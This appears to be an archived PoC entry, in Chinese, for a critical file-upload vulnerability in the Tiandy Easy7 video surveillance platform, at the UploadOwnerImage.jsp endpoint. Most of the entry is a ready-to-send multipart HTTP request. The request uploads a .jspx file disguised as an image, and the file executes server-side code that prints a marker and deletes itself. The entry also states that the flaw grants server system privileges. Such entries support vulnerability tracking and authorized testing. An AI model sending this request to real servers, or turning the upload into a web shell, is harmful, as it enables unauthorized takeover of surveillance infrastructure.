---
title: 天地伟业Easy7 /Easy7/apps/WebService/UploadOwnerImage.jsp 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 天地伟业
product: 天地伟业Easy7
published: '2026-04-24'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/HReHe8bEBRbOzKg7LMyjsaSlLohFFpR5VrSObGxWhNWC3YlrpVJs6N6a4bJLwyIZsOnKNPIc0dtzvu-OryxVin6hx7w2V6_i7peo_0zYhB8SzgkCU1ttd11kGWxEeBUsqlnaYXCVYVc
references:
- https://mrxn.net/jswz/easy7-apps-WebService-UploadOwnerImage-rce.html
- https://www.gm7.org/archives/94430
- https://www.ddpoc.com/DVB-2026-11104.html
- https://www.ddpoc.com/DVB-2024-6710.html
- https://github.com/Mr-xn/Penetration_Testing_POC
---

# 天地伟业Easy7 /Easy7/apps/WebService/UploadOwnerImage.jsp 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HReHe8bEBRbOzKg7LMyjsaSlLohFFpR5VrSObGxWhNWC3YlrpVJs6N6a4bJLwyIZsOnKNPIc0dtzvu-OryxVin6hx7w2V6_i7peo_0zYhB8SzgkCU1ttd11kGWxEeBUsqlnaYXCVYVc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：天地伟业Easy7
- **收录日期**：2026-04-24
- **PoC 状态**：Public

## 描述

天地伟业Easy7是由天地伟业技术有限公司推出的一款安防视频监控管理平台，提供视频监控设备接入、管理、播放、录像、存储、回放等核心功能，广泛应用于平安城市、智慧交通、金融安防、教育监控、司法监狱等安防场景。该系统支持多种视频设备接入，提供Web管理平台和移动端应用。天地伟业Easy7的 /Easy7/apps/WebService/UploadOwnerImage.jsp 接口存在文件上传漏洞，攻击者可通过构造恶意jspx文件上传到服务器，获取服务器系统权限。

## PoC

```http
POST /Easy7/apps/WebService/UploadOwnerImage.jsp HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=d4c3aadbb6fc4be1a13c465f0e36fcdc
Content-Length: 640
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Cache-Control: max-age=0

--d4c3aadbb6fc4be1a13c465f0e36fcdc
Content-Disposition: form-data; name="file"; filename="rfgzbteh.jspx"
Content-Type: images/jpeg

<?xml version="1.0" encoding="UTF-8"?><jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="2.1"><jsp:directive.page language="java" contentType="text/plain; charset=UTF-8" pageEncoding="UTF-8"/><jsp:directive.page import="java.io.File,java.util.UUID"/><jsp:scriptlet>out.print("ijzphqyestmgriutekei");try{String p=application.getRealPath(request.getRequestURI());File f=new File(p);if(f.exists()){f.delete();}}catch(Exception e){}</jsp:scriptlet></jsp:root>
--d4c3aadbb6fc4be1a13c465f0e36fcdc--
```

独立文件：[`pocs/2026/2026_天地伟业easy7-easy7-apps-webservice-uploadownerimage-jsp-文件上传漏洞.http`](../../pocs/2026/2026_天地伟业easy7-easy7-apps-webservice-uploadownerimage-jsp-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/easy7-apps-WebService-UploadOwnerImage-rce.html
- https://www.gm7.org/archives/94430
- https://www.ddpoc.com/DVB-2026-11104.html
- https://www.ddpoc.com/DVB-2024-6710.html
- https://github.com/Mr-xn/Penetration_Testing_POC
